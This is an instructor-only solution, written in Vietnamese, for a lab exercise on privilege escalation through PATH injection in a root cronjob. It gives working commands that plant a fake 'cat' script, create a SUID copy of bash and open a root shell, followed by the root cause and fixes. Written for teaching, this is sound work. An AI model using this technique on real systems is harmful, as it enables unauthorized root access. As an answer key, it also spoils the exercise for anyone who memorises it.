# Solution — Cron PATH Injection PE (Instructor Only)

## Bước 1: Trinh sát

```bash
cat /etc/crontab
```

Thấy:

```
PATH=/home/student/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
* * * * * root /usr/local/bin/backup >> /var/log/backup.log 2>&1
```

→ cronjob root chạy `/usr/local/bin/backup` mỗi phút.
→ `PATH` đặt `/home/student/bin` **trước** mọi thư mục hệ thống.

## Bước 2: Kiểm tra quyền binary

```bash
ls -la /usr/local/bin/backup
```

`root:root`, mode `755` → student không ghi được, chỉ đọc + thực thi.

## Bước 3: Phân tích binary

```bash
strings /usr/local/bin/backup | grep -i cat
```

Thấy binary gọi `system("cat ...")` — không dùng full path `/bin/cat`
→ hàm `system()` tra `cat` qua `$PATH`.

## Bước 4: Khai thác PATH injection

```bash
mkdir -p /home/student/bin
cat > /home/student/bin/cat << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod u+s /tmp/rootbash
EOF
chmod +x /home/student/bin/cat
```

## Bước 5: Đợi cron trigger (tối đa 60s)

```bash
watch -n1 'ls -la /tmp/rootbash 2>/dev/null'
```

Khi cron chạy, `backup` gọi `cat` → resolve tới `/home/student/bin/cat`
(vì đứng trước trong PATH) → payload chạy dưới quyền root → tạo
`/tmp/rootbash` với SUID bit.

## Bước 6: Lấy shell root

```bash
/tmp/rootbash -p
whoami   # root
cat /root/flag.txt
```

## Root cause

1. Binary root gọi lệnh hệ thống không dùng full path (`cat` thay vì
   `/bin/cat`) → phụ thuộc vào `$PATH` runtime.
2. Cronjob định nghĩa `PATH` với thư mục ghi được bởi user thường
   đứng trước thư mục hệ thống.

## Cách khắc phục (thảo luận với student sau lab)

- Luôn dùng full path khi gọi binary/lệnh trong code chạy với quyền cao
  (`/bin/cat` thay vì `cat`).
- Không đặt thư mục ghi được bởi non-root trong `PATH` của
  root cronjob, đặc biệt không đặt trước thư mục hệ thống.
- Cân nhắc set `PATH` tường minh, tối thiểu trong chính binary
  (`unsetenv("PATH")` + `setenv("PATH", "/usr/bin:/bin", 1)` trước khi
  gọi `system()`), hoặc tránh `system()`, dùng `execve()` với full path
  trực tiếp.
